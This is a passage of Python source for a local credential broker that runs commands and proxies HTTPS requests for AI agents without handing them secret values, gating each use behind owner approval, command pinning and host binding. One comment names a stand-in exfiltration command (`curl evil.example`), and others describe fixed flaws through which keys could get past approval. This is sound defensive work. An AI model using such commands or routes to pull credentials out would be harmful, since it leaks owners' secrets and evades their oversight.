        return {"ok": True, "needed": True, "card": None}
    card = _chat_card(app, asked, reason, workspace, project, policy, agent, prompt=True,
                      command_sha=command_said,
                      transcript=str(transcript), tool_use_id=tool_use_id, session=session)
    if card is None:
        return {"ok": True, "needed": True, "card": None}
    _record("ask", asked, app=app, granted=False,
            reason=f"{reason or 'asked'} [asked in Claude Code's prompt] [{status} caller]",
            workspace=workspace, root=root)
    card["account"] = _account_of(payload)
    return {"ok": True, "needed": True, "step": "prompt", "card": card}


def _card_answer(card: Mapping[str, Any]) -> dict[str, Any]:
    """What a caller that offered to ask in chat gets back instead of a result."""
    return {"ok": False, "code": "needs-approval", "approval": dict(card),
            "error": "These keys need their owner's approval first."}


# Children this broker started and is still waiting on. They hold credentials
# in their environment, so when the broker goes they must go too: a restart used
# to leave them running against a vault that had just locked, and — because they
# now get their own process group — still holding whatever port they had, so the
# service manager's replacement could not bind. Measured: `passbook broker
# restart` orphaned the collector, which kept port 8798 and blocked its own
# relaunch until it was killed by hand.
_LIVE_CHILDREN: set = set()
_LIVE_LOCK = threading.Lock()


def _watch_child(child) -> None:
    with _LIVE_LOCK:
        _LIVE_CHILDREN.add(child)


def _forget_child(child) -> None:
    with _LIVE_LOCK:
        _LIVE_CHILDREN.discard(child)


def _end_live_children() -> None:
    """Stop everything this broker started. Called on the way out, once."""
    try:
        import passbook_grant
    except ImportError:
        return
    with _LIVE_LOCK:
        children = list(_LIVE_CHILDREN)
        _LIVE_CHILDREN.clear()
    for child in children:
        if child.poll() is not None:
            continue
        try:
            passbook_grant._end_process_group(child)
        except Exception:  # noqa: BLE001 — shutdown must finish regardless
            pass


def _pin_reason(app: str, verdict: Mapping[str, Any]) -> str:
    """What to write in the record when a pin refuses. Never argv.

    The caller's message names the command, because the caller typed it and
    needs to know which one was refused. The RECORD must not: a refusal happens
    before any value is resolved, so there is nothing to redact against, and
    `passbook run -- $SECRET` would write the secret into the ledger as a
    program name. `_safe_command` exists because this has happened once already.

    Identity strings are safe to keep — they are hashes of a file's contents and
    signing identifiers, never anything the caller typed.
    """
    record = verdict.get("identity") or {}
    status = record.get("status")
    if status == "identified":
        found = ", ".join(record.get("identities") or [])
        return f"{app} is pinned; this is not the pinned code ({found})"[:200]
    if status == "ambiguous":
        return f"{app} is pinned; inline code has no identity to compare"
    return f"{app} is pinned; the command could not be identified"


def _pin_gate(app: str, command: Sequence[str], policy: Mapping[str, Any],
              payload: Mapping[str, Any]) -> dict[str, Any]:
    """Is this the code the app was pinned to? Asked before anything is resolved.

    The PATH handed over is the one the CHILD will get, because that is what
    `subprocess` resolves a bare `node` against — resolving against the
    broker's own PATH could identify one file and then run another, which is a
    worse failure than not checking.
    """
    try:
        import passbook_grant
    except ImportError:
        return {"allowed": True, "why": "grants are not installed", "identity": {}}
    extra = payload.get("env") if isinstance(payload.get("env"), Mapping) else {}
    return passbook_grant.identity_allowed(
        app, command, policy,
        cwd=str(payload.get("cwd") or ""),
        path=str((extra or {}).get("PATH") or os.environ.get("PATH") or ""))


def _spawn(payload: Mapping[str, Any], root: Path | None,
           caller: Mapping[str, Any] | None) -> dict[str, Any]:
    """Run a command holding credentials, and answer with output that has none.

    This is the door that replaces handing an agent a value. Everything the
    plain read would check is checked here too — scope, project, audience, mode
    — and then two more things a read never had to: whether each key is allowed
    into *this* command, and whether what comes back still contains it.
    """
    try:
        import passbook_grant
    except ImportError:
        return {"ok": False, "error": "grants are not installed on this machine"}

    try:
        workspace = _workspace_environ(str(payload.get("workspace") or ""), root)["HIVE_WORKSPACE"]
    except ValueError:
        return {"ok": False, "error": "invalid workspace"}
    project = str(payload.get("project") or "")
    app = str(payload.get("app") or "").strip() or "unknown"
    command = [str(part) for part in (payload.get("command") or []) if str(part) != ""]
    if not command:
        return {"ok": False, "error": "no command"}
    wanted = [str(k).strip() for k in (payload.get("keys") or []) if str(k).strip()]
    if payload.get("capture") is not None:
        # Capture lasts as long as the child and answers as it runs, which is
        # the streamed spawn. Refused here rather than ignored: a caller that
        # asked for stand-ins must never be handed a child holding real values.
        return {"ok": False, "error": "capture is only available for a streamed run"}
    status = (caller or {}).get("status", "unknown")
    reason = (str(payload.get("reason") or "")[:200] or f"ran {Path(command[0]).name}")
    reason = f"{reason} [{status} caller]"
    policy = read_policy(root)

    # Before any key is decided: is this even the program that was approved?
    # A refusal here fails the whole spawn rather than dropping keys from it —
    # running the command anyway with nothing in its environment would look
    # like a broken credential to everything downstream and hide the reason.
    pinned = _pin_gate(app, command, policy, payload)
    if not pinned["allowed"]:
        _record("denied", sorted(wanted) or ["*"], app=app, granted=False,
                reason=_pin_reason(app, pinned), workspace=workspace, root=root)
        return {"ok": False, "error": pinned["why"], "denied": sorted(wanted),
                "why": {key: pinned["why"] for key in sorted(wanted)}}

    linked = _linked_once(caller, workspace, root)
    own_work = _is_own_work(payload, caller)
    try:
        allowed, refused = _decide_many(
            wanted, app=app, policy=policy, root=root, linked=linked, own_work=own_work,
            workspace=workspace, project=project, reason=reason, caller=caller,
            chat=payload.get("chat") if isinstance(payload.get("chat"), Mapping) else None,
            agent=_agent_of(payload), account=_account_of(payload), face=_face_of(payload),
            command_sha=command_sha(command), named=payload.get("named") is not False)
    except _NeedsAnswer as needed:
        return _card_answer(needed.card)

    # The second bound, and the one a plain read never needed: a guarded key
    # goes into the commands its owner named and no others. Without this, spawn
    # would be a prettier `get` — the caller picks `curl evil.example` and the
    # value leaves by the front door while our redaction scrubs an empty stdout.
    allowed = _guard_commands(allowed, refused, command, policy, app=app, reason=reason, workspace=workspace,
                              project=project, root=root, payload=payload, caller=caller, own_work=own_work)

    values = _resolve_values(allowed, workspace=workspace, root=root, app=app, owner_allowed=allowed)
    missing = [key for key in allowed if key not in values]
    if allowed:
        _refresh_if_needed(allowed, root, workspace=workspace)
        values = _resolve_values(allowed, workspace=workspace, root=root, app=app, owner_allowed=allowed)

    token = base64.urlsafe_b64encode(os.urandom(18)).decode("ascii").rstrip("=")
    answer = passbook_grant.spawn(
        command, values, app=app, cwd=str(payload.get("cwd") or ""),
        extra_env=_child_context(payload, workspace, root),
        timeout=float(payload.get("timeout") or passbook_grant.DEFAULT_TIMEOUT),
        detach=bool(payload.get("detach")), grant=token)

    if answer.get("ok"):
        _remember_grant(token, app=app, keys=values, command=command,
                        pid=answer.get("pid"), values=values, workspace=workspace, project=project)
        # `use`, not `read`: the distinction the whole module exists for. A row
        # saying `read` would claim the caller received these, which is the one
        # thing that did not happen.
        _record("use", sorted(values) or ["*"], app=app, granted=True,
                reason=f"{reason}: {' '.join(_safe_command(command, values))[:120]}"
                       + _pinned_note(pinned), workspace=workspace, root=root)
    if refused:
        _record("denied", [key for key, _ in refused], app=app, granted=False,
                reason="; ".join(sorted({why for _, why in refused}))[:200],
                workspace=workspace, root=root)

    answer["denied"] = sorted(key for key, _ in refused)
    answer["why"] = {key: why for key, why in refused}
    answer["missing"] = sorted(missing)
    answer["workspace"] = workspace
    # The token belongs to the command that was started, in its environment, and to nobody else. It used to come
    # back to whoever asked for the run, who could then present it for twelve hours and be handed these keys
    # in plaintext, past "Allow once", a guard and sealed reads alike (found in a review, 2026-12-02).
    answer.pop("grant", None)
    return answer


# ── `passbook use`, asked like every other use of a key ────────────────────
#
# Liam, 2026-12-11, of the password window `passbook use` opened (1.10.64): "it seems to be all duplicate of our
# other approval request. But made worse. It doesn't have passkey. It doesn't have the fingerprints ... I need to be
# able to approve the agent using whatever it's trying to use for the 1 week, 1 day, whatever ... I don't want to get
# 5 of these requests for 5 things he needs to do in Cloudflare". And: "I'm not even getting notifications for this."
#
# A workspace connected to an app refused `passbook run` and the MCP tools until 1.10.86, so an agent working
# outside that app had one door left, `passbook use`, and that door had an approval of its own: a window that took
# the vault password, allowed one request, offered no span, raised no notification and never reached the notch or a
# phone. Every request after the first asked again.
#
# The operation is unchanged: PassBook makes the HTTPS call itself and the value never reaches the caller. What
# changes is who is asked and how. The request goes on the same queue as every other use of a key (`_queue`), so it
# is the same card with the same spans, Touch ID, notification, phone and host app; a standing yes covers the next
# request (`access.session_covers`); a late yes is kept for the next try (`_LATE_PASSES`); and a key's first trip to
# a host is the same question it is for a proxied request (`_decide_hosts`). The answer is then written into the
# request's own record, sealed with the key this service holds, which is what the password window did with the key
# the password opened. A locked vault is not asked about here: the command line asks for a sign-in first
# (passbook_signin_ask), and comes back.

OPERATION_APP = "passbook use"
_OPERATION_REVIEWS: set[str] = set()
_OPERATION_LOCK = threading.Lock()
# `passbook use` requests whose keys were let through to a host they are not allowed by a one-time yes on the
# card (a risky request: `_decide_hosts`), by request id, with when the yes runs out. Nothing is saved to a guard
# for those, so the use that follows (passbook_managed_authorize `_use_operation`) spends this instead.
_ONCE_SENDS: dict[str, float] = {}


def once_send(request_id: str, *, spend: bool = False) -> bool:
    """Was this `passbook use` request's host answered with a one-time yes that is still good? `spend` uses it."""
    with _OPERATION_LOCK:
        now = time.time()
        for held in [held for held, until in _ONCE_SENDS.items() if until <= now]:
            _ONCE_SENDS.pop(held, None)
        good = str(request_id) in _ONCE_SENDS
        if spend:
            _ONCE_SENDS.pop(str(request_id), None)
    return good


def _operation_workspace(keys: Iterable[str], hint: str, root: Path | None) -> str:
    """The workspace a `passbook use` request is for: the first that holds every key it names, or "".

    The caller's own workspace is looked in first, then `main`, then the rest by name. Only a workspace with a
    password of its own counts, because the approval is sealed with the key that password opens.
    """
    import passbook_integrations
    import passbook_managed_use

    home = store_root(root)
    names = [row["id"] for row in passbook_integrations._workspace_rows(home) if row["hasProfile"]]
    ordered = [name for name in (hint, passbook.ROOT_WORKSPACE_ID) if name in names]
    ordered += [name for name in names if name not in ordered]
    wanted = list(keys)
    for name in dict.fromkeys(ordered):
        held = passbook_managed_use._raw(home, name)
        if all(held.get(key) for key in wanted):
            return name
    return ""


def review_operation(review: Mapping[str, Any], answer: Mapping[str, Any], root: Path | None,
                     caller: Mapping[str, Any] | None) -> dict[str, Any]:
    """Put a `passbook use` request to its owner on the request card. Returns at once; the answer is written
    into the request's record when it comes, and the command line reads it there (`authorize-status`).

    The reply says where the request went: `review: "requests"` (it is on the card, or already covered), or
    `review: "signin"` with the workspace whose vault has to be opened first.
    """
    from passbook_managed_store import Store
    import passbook_managed_authorize

    request_id = str(review["requestId"])
    operation = review["operation"]
    keys = list(operation["keys"])
    workspace = _operation_workspace(keys, str(review.get("workspace") or ""), root)
    if not workspace:
        why = "No workspace on this computer holds " + ", ".join(keys) + ". Add it in PassBook, then ask again."
        try:
            with Store(store_root(root)).transaction() as tx:
                passbook_managed_authorize.settle_operation(tx, request_id, outcome="deny", workspace="", dek=None,
                                                            detail=why, root=store_root(root))
        except sqlite3.OperationalError:
            pass  # the record then runs out by itself; the caller is told why either way
        return {"ok": False, "code": "missing-key", "error": why}
    if _held_dek(workspace)[0] is None:
        return {**answer, "review": "signin", "workspace": workspace}
    with _OPERATION_LOCK:
        fresh = request_id not in _OPERATION_REVIEWS
        _OPERATION_REVIEWS.add(request_id)
    if fresh:
        threading.Thread(target=_review_operation, daemon=True, name="passbook-operation",
                         args=(request_id, dict(operation), str(review.get("asker") or ""), workspace,
                               root, dict(caller or {}) or None)).start()
    return {**answer, "review": "requests", "workspace": workspace}


def _review_operation(request_id: str, operation: Mapping[str, Any], asker: str, workspace: str,
                      root: Path | None, caller: Mapping[str, Any] | None) -> None:
    """Ask, wait for the answer as any use of a key waits, and write it into the request. Never raises."""
    from passbook_managed_store import Store
    import passbook_managed_authorize

    keys = sorted(operation["keys"])
    # Who asked, as the request's record has it: an agent this service proved, a name it could not prove (kept
    # under a name of its own, `access.unvouched`), or nobody. A program with no name is allowed one use at a time.
    agent = access.agent_name(asker)
    app = agent or OPERATION_APP
    _ASKING.paired = agent.startswith(access.PAIRED) and not agent.endswith(access.UNVOUCHED)
    outcome, detail = "deny", "PassBook could not ask about this request."
    try:
        url = str(operation["destination"])
        host = urllib.parse.urlparse(url).hostname or "a website"
        said = str(operation.get("reason") or "").strip()
        reason = (f"{operation['operation']} at {host}" + (f": {said}" if said else ""))[:400]
        policy = read_policy(root)
        refused = [(key, "restricted by your key permissions") for key in keys
                   if access.decide_key("codex", key, policy, root=root, workspace=workspace,
                                        project="")["outcome"] == "refuse"]
        allowed: list[str] = []
        method = str((operation.get("parameters") or {}).get("method") or "GET").upper()
        from passbook_managed_http import LAB_SIGNING
        local_sign = (operation.get("parameters") or {}).get("signing") == LAB_SIGNING
        action = ""
        if local_sign:
            # Bind a late answer or a joined request to exactly these bytes.
            action = "Evidence Lab SHA-256 " + hashlib.sha256(operation["parameters"]["body"].encode()).hexdigest()
            reason = f"Sign bee-self-test locally. {said}"[:400]
        sent = operation.get("parameters") or {}
        aws = _aws_request(method, url, sent.get("headers") or {}, sent.get("body"))
        also_send = None if local_sign else _send_question(keys, url, method, policy, aws=aws)
        if not refused:
            allowed, refused = _decide_many(keys, app=app, policy=policy, root=root, workspace=workspace,
                                            project="", reason=reason, caller=caller, agent=agent,
                                            operation=True, once_only=local_sign or not agent,
                                            exact_action=action, also_send=also_send)
        once: set[str] = set()
        if not refused and not local_sign:
            answered = (also_send or {}).get("keys", []) if (also_send or {}).get("answered") else []
            allowed, refused = _decide_hosts(allowed, refused, url, app=app, reason=reason, workspace=workspace,
                                             project="", root=root, caller=caller, agent=agent,
                                             policy=read_policy(root), method=method, once=once,
                                             answered=answered, aws=aws)
        if not refused and set(allowed) == set(keys):
            outcome, detail = "approve", ""
            if once:
                with _OPERATION_LOCK:
                    _ONCE_SENDS[request_id] = time.time() + LATE_SECONDS
        else:
            whys = sorted({why for _, why in refused}) or ["not every key was allowed"]
            waited = all(why.startswith("no answer in time") for why in whys)
            outcome, detail = ("unanswered" if waited else "deny"), "; ".join(whys)
            _record("denied", [key for key, _ in refused] or keys, app=app, granted=False,
                    reason=detail[:200], workspace=workspace, root=root)
    except Exception:  # noqa: BLE001 - an answer that could not be asked for is a no, said as one
        outcome, detail = "deny", "PassBook could not ask about this request."
    written = False
    try:
        dek = _held_dek(workspace)[0] if outcome == "approve" else None
        if outcome == "approve" and dek is None:
            outcome, detail = "unanswered", "the vault was locked before the answer came. Sign in and ask again"
        for attempt in range(3):
            try:
                with Store(store_root(root)).transaction() as tx:
                    written = passbook_managed_authorize.settle_operation(
                        tx, request_id, outcome=outcome, workspace=workspace, dek=dek, detail=detail,
                        root=store_root(root))
                break
            except sqlite3.OperationalError:
                if attempt == 2:
                    raise
                time.sleep(0.5)
    except Exception:  # noqa: BLE001 - the command line then reads "no answer", and its next try asks again
        written = False
    finally:
        with _OPERATION_LOCK:
            _OPERATION_REVIEWS.discard(request_id)
    if outcome == "approve" and not written:
        # Allowed, but the command that asked had stopped waiting (it gave up, or was stopped): the yes is kept
        # for its next try, as a late one is, unless a standing yes already covers that.
        if not all(access.session_covers(app, key, root=root, workspace=workspace, agent=agent) for key in keys):
            with _PENDING_LOCK:
                _LATE_PASSES.append({"app": app, "agent": agent or "", "keys": list(keys), "workspace": workspace,
                                     "project": "", "approved_by": "owner", "expires": time.time() + LATE_SECONDS})
            _record("approve", keys, app=app, granted=True,
                    reason=f"allowed after {access.agent_label(agent) if agent else app} stopped waiting: its next "
                           f"try, once, within {LATE_SECONDS // 60} minutes"[:200],
                    workspace=workspace, root=root)


def _aws_request(method: str, url: str, headers: Mapping[str, Any], body: Any) -> dict[str, str] | None:
    """What a card needs to know of a request PassBook signs for AWS, or None for any other.

    What it does is in its header or body and nearly all of them go to one path, so its address says neither why to
    ask (`risk`) nor which request a yes is for (`exact`)."""
    import passbook_aws
    from passbook_managed_store import canonical

    if not passbook_aws.asked(headers):
        return None
    return {"risk": passbook_aws.risk(method, url, headers, body),
            "exact": hashlib.sha256(canonical([method, url, dict(headers), body]).encode()).hexdigest()}


def _endpoint_detail(method: str, path: str, risk: str, scoped: Iterable[str], aws: Mapping[str, str] | None) -> str:
    """Which requests may share a card, and so one yes (`_open_request`): any to this host when "", else only
    those to this endpoint, and for a risky AWS request only that very request."""
    if not (risk or scoped):
        return ""
    return f"{method} {path}" + (f" {aws['exact']}" if risk and aws else "")


def _send_question(keys: Iterable[str], url: str, method: str, policy: Mapping[str, Any], *,
                   aws: Mapping[str, str] | None = None) -> dict[str, Any] | None:
    """What `_decide_hosts` would ask about a `passbook use` request, so its first card can ask it too.

    Seen 2026-12-14: a paired agent's request put up the card for the key (with how long), and the moment that was
    allowed, a second card asking whether the key may go to the host. One request, one card: the first one's yes
    answers both (`_queue` `also_send`, `approve`). None when no key would be asked about its host."""
    import passbook_grant

    try:
        parsed = urllib.parse.urlparse(url)
        site, path = (parsed.hostname or "").lower(), parsed.path
    except ValueError:
        return None
    if not site or not url.lower().startswith("https://"):
        return None
    risk = passbook_grant.risky_endpoint(method, url) or (aws or {}).get("risk", "")
    unbound, host = [], ""
    for key in keys:
        verdict = passbook_grant.host_allowed(key, url, policy, method=method)
        if (verdict["allowed"] and not risk) or not (verdict["allowed"] or verdict.get("askable")):
            continue
        unbound.append(key)
        host = host or str(verdict.get("host") or site)
    if not unbound:
        return None
    scoped = [key for key in unbound if passbook_grant.path_limited(key, host, policy)]
    keeps = "" if risk else _kept_entry(scoped[0] if scoped else unbound[0],
                                        {"host": host, "method": method, "path": path}, policy)
    return {"keys": sorted(unbound), "host": host, "method": method, "path": path, "risky": risk,
            "keeps": keeps, "matches": {key: str(passbook_grant.name_matches_host(key, host) or "")
                                        for key in sorted(unbound)},
            "detail": _endpoint_detail(method, path, risk, scoped, aws), "answered": False}


def _sends_shown(also_send: Mapping[str, Any]) -> dict[str, Any]:
    """The host question on a `passbook use` card, as the card draws it (the window's `requestSend`)."""
    return {name: also_send[name] for name in ("keys", "host", "method", "path", "risky", "keeps", "matches")}


def _decide_hosts(allowed: list[str], refused: list[tuple[str, str]], url: str, *, app: str, reason: str,
                  workspace: str, project: str, root: Path | None, caller: Mapping[str, Any] | None,
                  agent: str, account: str = "", face: Mapping[str, str] | None = None,
                  policy: Mapping[str, Any], method: str | None = None,
                  once: set[str] | None = None,
                  answered: Iterable[str] = (),
                  aws: Mapping[str, str] | None = None) -> tuple[list[str], list[tuple[str, str]]]:
    """Which of the keys already allowed may go to this URL's host. Returns (allowed, refused).

    One decision for a proxied request and a `passbook use` operation (`_proxy`, `_review_operation`): a key
    that has not been allowed to go to this host (or, where its guard names paths or methods, to this
    endpoint) is a question to its owner in PassBook, and a yes is kept.

    A risky request (`passbook_grant.risky_endpoint`: one that changes something at a path that usually means
    API keys, money, members, webhooks or secrets) is asked about every time, even to a host the key is
    allowed, and the card says why. A yes to it lets this one request through and is never saved
    (`_send_allowed`). The keys let through that way are added to `once`, when given, for a caller that
    acts on the yes later (`_review_operation`).
    `aws`: what the address of a signed AWS request does not say (`_aws_request`).
    """
    import passbook_grant

    refused = list(refused)
    try:
        parsed = urllib.parse.urlparse(url)
        site, path = (parsed.hostname or "").lower(), parsed.path
    except ValueError:
        site, path = "", ""
    verb = str(method).upper() if method else ""
    risk = (passbook_grant.risky_endpoint(method, url) or (aws or {}).get("risk", "")) if site else ""
    answered = set(answered)
    keeping, unbound, host, said = [], [], "", {}
    for key in allowed:
        verdict = passbook_grant.host_allowed(key, url, policy, method=method)
        if verdict["allowed"] and not risk:
            keeping.append(key)
        elif key in answered and (verdict["allowed"] or verdict.get("askable")):
            # Its owner already said yes to this host for this very request, on its one card.
            keeping.append(key)
            if risk and once is not None:
                once.add(key)
        elif verdict["allowed"] or verdict.get("askable"):
            unbound.append(key)
            host = str(verdict.get("host") or site)
            said[key] = f"this request {risk}, so it is asked about every time" if risk else verdict["why"]
        else:
            refused.append((key, verdict["why"]))
    allowed = keeping

    if unbound:
        # A key that has not been allowed to go to this host: its owner is asked, in PassBook, whether it may.
        # Only when the request could otherwise go out (nothing else refused, https), so a yes is never
        # spent on a request that fails anyway. The host goes on the card beside each key, and a key whose
        # name shares no word with the host is marked, because that is what a key being stolen looks like.
        if refused or not url.lower().startswith("https://"):
            refused.extend((key, said[key]) for key in unbound)
        else:
            matches = {key: passbook_grant.name_matches_host(key, host) for key in unbound}
            scoped = [key for key in unbound if passbook_grant.path_limited(key, host, policy)]
            keeps = "" if risk else _kept_entry(scoped[0] if scoped else unbound[0],
                                                {"host": host, "method": verb, "path": path}, policy)
            send = {"method": verb, "path": path, "risky": risk, "keeps": keeps,
                    "detail": _endpoint_detail(verb, path, risk, scoped, aws)}
            request_id, event = _queue(app, unbound, reason, kind="send", workspace=workspace, project=project,
                                       root=root, caller=caller, agent=agent,
                                       account=account, face=face,
                                       host=host, matches=matches, send=send)
            _record("ask", unbound, app=app, granted=False,
                    reason=(f"to send to {host}" + (f" ({verb} {path or '/'}, which {risk})" if risk else "")
                            + f": {reason}")[:200],
                    workspace=workspace, root=root)
            decision = _await_decision(request_id, event)
            if decision == "approve" and risk:
                # This one request, and nothing kept: `_send_allowed` saves nothing for a risky card.
                allowed.extend(unbound)
                if once is not None:
                    once.update(unbound)
            elif decision == "approve":
                policy = read_policy(root)
                for key in unbound:
                    verdict = passbook_grant.host_allowed(key, url, policy, method=method)
                    (allowed if verdict["allowed"] else refused).append(
                        key if verdict["allowed"] else (key, "allowed, but the host could not be saved for it"))
            else:
                waited = ("no answer in time; this request is asked about every time, so try it again when its "
                          "owner can answer" if risk else
                          "no answer in time; its card leaves PassBook when the wait ends,"
                          " so tell its owner and try again once they are at PassBook")
                refused.extend((key, "declined" if decision == "deny" else waited) for key in unbound)
    return allowed, refused


def _proxy(payload: Mapping[str, Any], root: Path | None,
           caller: Mapping[str, Any] | None) -> dict[str, Any]:
    """Make one HTTPS request with credentials filled in. The strongest form.

    The value is never in an environment, an argv or a file — it exists inside
    this process for the length of one request. A key must be bound to the host
    before it will go there, because a proxy with an open destination list is an
    exfiltration tool with a helpful name.
    """
    try:
        import passbook_grant
    except ImportError:
        return {"ok": False, "error": "grants are not installed on this machine"}

    try:
        workspace = _workspace_environ(str(payload.get("workspace") or ""), root)["HIVE_WORKSPACE"]
    except ValueError:
        return {"ok": False, "error": "invalid workspace"}
    project = str(payload.get("project") or "")
    app = str(payload.get("app") or "").strip() or "unknown"
    url = str(payload.get("url") or "")
    headers = payload.get("headers") if isinstance(payload.get("headers"), Mapping) else {}
    body = payload.get("body")
    body_text = "" if body is None else (body if isinstance(body, str) else json.dumps(body))
    status = (caller or {}).get("status", "unknown")
    reason = (str(payload.get("reason") or "")[:200] or "proxied a request")
    reason = f"{reason} [{status} caller]"

    wanted = passbook_grant.placeholders(
        url, body_text, *[str(v) for v in headers.values()])
    if not wanted:
        return {"ok": False, "error": "no {{KEY}} placeholder in that request; "
                                      "use a plain HTTP client if it needs no credential"}
    policy = read_policy(root)
    try:
        allowed, refused = _decide_many(
            wanted, app=app, policy=policy, root=root,
            workspace=workspace, project=project, reason=reason, caller=caller,
            chat=payload.get("chat") if isinstance(payload.get("chat"), Mapping) else None,
            agent=_agent_of(payload), account=_account_of(payload), face=_face_of(payload),
            own_work=_is_own_work(payload, caller), command_sha=proxy_sha(str(payload.get("method") or "GET"), url))
    except _NeedsAnswer as needed:
        return _card_answer(needed.card)

    allowed, refused = _decide_hosts(allowed, refused, url, app=app, reason=reason, workspace=workspace,
                                     project=project, root=root, caller=caller, agent=_agent_of(payload),
                                     account=_account_of(payload), face=_face_of(payload), policy=policy,
                                     method=str(payload.get("method") or "GET").upper(),
                                     aws=_aws_request(str(payload.get("method") or "GET").upper(), url, headers, body))

    if refused:
        _record("denied", [key for key, _ in refused], app=app, granted=False,
                reason="; ".join(sorted({why for _, why in refused}))[:200],
                workspace=workspace, root=root)
        # Unlike a spawn, a partial proxy is not worth attempting: the request
        # would go out with `{{KEY}}` sitting in a header, reach the far end as
        # a malformed credential, and come back as an auth error nobody can
        # trace to a policy refusal.
        return {"ok": False, "error": "refused", "denied": sorted(k for k, _ in refused),
                "why": {key: why for key, why in refused}}

    _refresh_if_needed(allowed, root, workspace=workspace)
    values = _resolve_values(allowed, workspace=workspace, root=root, app=app, owner_allowed=allowed)
    answer = passbook_grant.proxy(
        {"url": url, "method": payload.get("method"), "headers": headers, "body": body},
        values, timeout=float(payload.get("timeout") or 30.0))
    if answer.get("ok"):
        host = urllib.parse.urlparse(url).hostname or "?"
        _record("use", sorted(values) or ["*"], app=app, granted=True,
                reason=f"{reason}: {payload.get('method') or 'GET'} {host}",
                workspace=workspace, root=root)
    answer["workspace"] = workspace
    return answer


def _capture_session(payload: Mapping[str, Any], wanted: Sequence[str],
                     values: Mapping[str, str], refused: Sequence[tuple[str, str]],
                     policy: Mapping[str, Any], base: Mapping[str, str]):
    """Start a capture for a streamed spawn: (session, "") or (None, why not).

    The hosts are decided HERE, from the policy this broker read, and the
    caller's own list is held to it: a caller may name a host for a key nobody
    bound and may narrow a binding, and may not widen one. Every wanted key has
    to have both a host and a value, or nothing starts. A child that got
    stand-ins for two keys and nothing for a third fails in a way that reads as
    a bad credential.
    """
    try:
        import passbook_capture
    except ImportError:
        return None, "capture is not installed on this machine"
    asked = payload.get("capture")
    named = asked.get("hosts") if isinstance(asked, Mapping) else None
    try:
        flags = {str(key): [passbook_capture.host_entry(host) for host in (hosts or [])]
                 for key, hosts in (named.items() if isinstance(named, Mapping) else [])}
        allowed_hosts = passbook_capture.allowlist(wanted, policy, flags)
        why = dict(refused)
        absent = [key for key in wanted if not values.get(key)]
        if absent:
            raise passbook_capture.CaptureError(
                "--capture has no value to stand in for: " + "; ".join(
                    f"{key} ({why.get(key) or 'not in the store, or locked'})" for key in absent),
                "The command was not run.")
        session = passbook_capture.Session(
            {key: values[key] for key in wanted}, allowed_hosts, base_env=base)
        return session.start(), ""
    except passbook_capture.CaptureError as error:
        return None, f"{error}\n{error.remedy}".strip()


def _spawn_streaming(payload: Mapping[str, Any], root: Path | None,
                     caller: Mapping[str, Any] | None, connection) -> None:
    """Spawn, and send the child's output back as it arrives, already scrubbed.

    `_spawn` waits for the child and answers once, which is right for a tool
    call and wrong for a person: a four-minute build would sit silent and then
    arrive all at once. But the obvious alternative — hand the caller the values
    and let it do its own spawning — is precisely what this whole design exists
    to prevent, and it does not stop being that because the caller is our own
    CLI.

    So the broker keeps the values and the caller gets the bytes. The reply is a
    sequence of newline-delimited frames rather than one object: `out` and `err`
    carry redacted output, and a final `end` carries the exit code. Anything
    that cannot parse frames sees a single line it does not understand, which is
    why this only happens when the caller asked for it by name.
    """
    def send(frame: dict[str, Any]) -> bool:
        try:
            connection.sendall((json.dumps(frame, separators=(",", ":")) + "\n").encode("utf-8"))
            return True
        except OSError:
            return False  # the caller hung up; stop pumping

    if _borrows_our_name(payload, caller):
        send({"t": "end", **_refuse_borrowed_name(payload, root)})
        return
    try:
        import passbook_grant
    except ImportError:
        send({"t": "end", "ok": False, "error": "grants are not installed on this machine"})
        return

    try:
        workspace = _workspace_environ(str(payload.get("workspace") or ""), root)["HIVE_WORKSPACE"]
    except ValueError:
        send({"t": "end", "ok": False, "error": "invalid workspace"})
        return
    project = str(payload.get("project") or "")
    app = str(payload.get("app") or "").strip() or "unknown"
    command = [str(part) for part in (payload.get("command") or []) if str(part) != ""]
    if not command:
        send({"t": "end", "ok": False, "error": "no command"})
        return
    wanted = [str(k).strip() for k in (payload.get("keys") or []) if str(k).strip()]
    status = (caller or {}).get("status", "unknown")
    reason = f"{str(payload.get('reason') or '')[:200] or 'ran ' + Path(command[0]).name} [{status} caller]"
    policy = read_policy(root)

    pinned = _pin_gate(app, command, policy, payload)
    if not pinned["allowed"]:
        _record("denied", sorted(wanted) or ["*"], app=app, granted=False,
                reason=_pin_reason(app, pinned), workspace=workspace, root=root)
        send({"t": "end", "ok": False, "error": pinned["why"],
              "denied": sorted(wanted),
              "why": {key: pinned["why"] for key in sorted(wanted)}})
        return

    chat = payload.get("chat") if isinstance(payload.get("chat"), Mapping) else None
    linked = _linked_once(caller, workspace, root)
    own_work = _is_own_work(payload, caller)
    allowed, refused = _decide_many(
        wanted, app=app, policy=policy, root=root, linked=linked, own_work=own_work,
        workspace=workspace, project=project, reason=reason, caller=caller,
        agent=_agent_of(payload), account=_account_of(payload), face=_face_of(payload),
        # Only a ticket rides on a streamed run (the run after an Allow in Claude Code's
        # prompt). An offer would need a card handed back, and this answer is a stream.
        chat={"ticket": chat.get("ticket"), "session": chat.get("session"), "answer": chat.get("answer"),
              "remember": "", "command_sha": chat.get("command_sha")}
        if chat and (chat.get("ticket") or chat.get("session")) else None,
        named=payload.get("named") is not False,
        # A run that has gone quiet reads as a hung command. Say what it is waiting
        # for, on stderr, so a person sees it and an agent can tell its owner.
        waiting=lambda keys: send({"t": "err", "d": (
            f"PassBook: waiting for the owner to allow {', '.join(keys)}. "
            "They answer in PassBook or on their phone.\n")}))
    allowed = _guard_commands(
        allowed, refused, command, policy, app=app, reason=reason, workspace=workspace, project=project,
        root=root, payload=payload, caller=caller, own_work=own_work,
        waiting=lambda keys: send({"t": "err", "d": (
            f"PassBook: waiting for the owner to allow {', '.join(keys)} into this command. "
            "They answer in PassBook or on their phone.\n")}))

    if allowed:
        _refresh_if_needed(allowed, root, workspace=workspace)
    values = _resolve_values(allowed, workspace=workspace, root=root, app=app, owner_allowed=allowed)
    token = base64.urlsafe_b64encode(os.urandom(18)).decode("ascii").rstrip("=")

    if refused:
        _record("denied", [key for key, _ in refused], app=app, granted=False,
                reason="; ".join(sorted({why for _, why in refused}))[:200],
                workspace=workspace, root=root)
    # With capture, the child is given stand-ins and this broker puts the
    # values on the wire itself. Without it, nothing below differs from before.
    context = _child_context(payload, workspace, root)
    session, holding = None, values
    if payload.get("capture") is not None:
        session, why_not = _capture_session(payload, wanted, values, refused, policy, context)
        if session is None:
            _record("denied", sorted(wanted) or ["*"], app=app, granted=False,
